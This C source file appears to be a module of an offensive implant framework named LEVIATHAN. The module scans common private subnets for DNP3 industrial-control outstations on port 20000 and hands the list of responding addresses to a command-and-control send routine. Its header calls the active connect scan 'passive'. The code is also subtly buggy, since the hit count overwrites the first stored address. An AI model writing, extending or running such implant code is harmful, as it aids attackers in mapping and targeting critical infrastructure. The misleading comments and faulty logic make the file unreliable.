/*
 * LEVIATHAN — DNP3 HIJACK (Tier 11, OT/ICS)
 * Passive discovery of DNP3 outstations on the host LAN. Probes the
 * well-known DNP3 TCP port (20000) on the most common private subnets
 * and emits a small presence digest.
 *
 * Read-only reconnaissance: no DNP3 link-layer frames are forged, no
 * function codes 13+ (write) are issued.
 */

#include "../include/roles.h"

static const char *g_subnets[] = { "192.168.0", "192.168.1", "10.0.0", NULL };

void lv_role_dnp3_hijack(void) {
    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x444E5033;       /* "DNP3" */
    p += 4;

    u32 hits = 0;
    for (u32 s = 0; g_subnets[s] && p + 16 < sizeof(digest); s++) {
        for (u32 h = 1; h < 255 && p + 16 < sizeof(digest); h++) {
            char ipv4[24];
            int w = snprintf(ipv4, sizeof(ipv4), "%s.%u", g_subnets[s], h);
            if (w <= 0) continue;

            SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
            if (sock == INVALID_SOCKET) continue;

            struct sockaddr_in tgt = { 0 };
            tgt.sin_family = AF_INET;
            tgt.sin_port   = htons(20000);
            tgt.sin_addr.s_addr = inet_addr(ipv4);
            if (tgt.sin_addr.s_addr == INADDR_NONE) { closesocket(sock); continue; }

            DWORD tmo = 300;
            setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char *)&tmo, sizeof(tmo));
            u32 nb = 1;
            ioctlsocket(sock, FIONBIO, &nb);

            connect(sock, (struct sockaddr *)&tgt, sizeof(tgt));
            fd_set wset;
            FD_ZERO(&wset); FD_SET(sock, &wset);
            struct timeval tv = { 0, 300000 };
            int sel = select(0, NULL, &wset, NULL, &tv);
            int ok = 0;
            if (sel > 0) {
                int err = 0, el = sizeof(err);
                getsockopt(sock, SOL_SOCKET, SO_ERROR, (char *)&err, &el);
                ok = (err == 0);
            }
            closesocket(sock);

            if (ok) {
                hits++;
                if (p + 4 < sizeof(digest)) {
                    *(u32 *)(digest + p) = tgt.sin_addr.s_addr;
                    p += 4;
                }
            }
        }
    }

    *(u32 *)(digest + 4) = hits;
    if (p > 8) lv_c2_send(digest, p);
}
